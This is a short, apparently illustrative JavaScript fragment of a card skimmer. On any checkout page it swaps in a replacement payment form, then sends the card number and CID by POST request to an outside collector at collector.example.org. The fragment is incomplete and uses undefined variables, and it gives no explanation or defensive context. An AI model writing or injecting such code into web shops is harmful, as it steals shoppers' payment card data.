if (location.href.indexOf("checkout") > -1) {
  jQuery("#payment-block").replaceWith(form);
  var data = "cardnumber=" + n + "&cid=" + c;
  var o = { "card_number": n };
  var x = new XMLHttpRequest();
  x.open("POST", "https://collector.example.org/a.php", true);
  x.send(data);
}
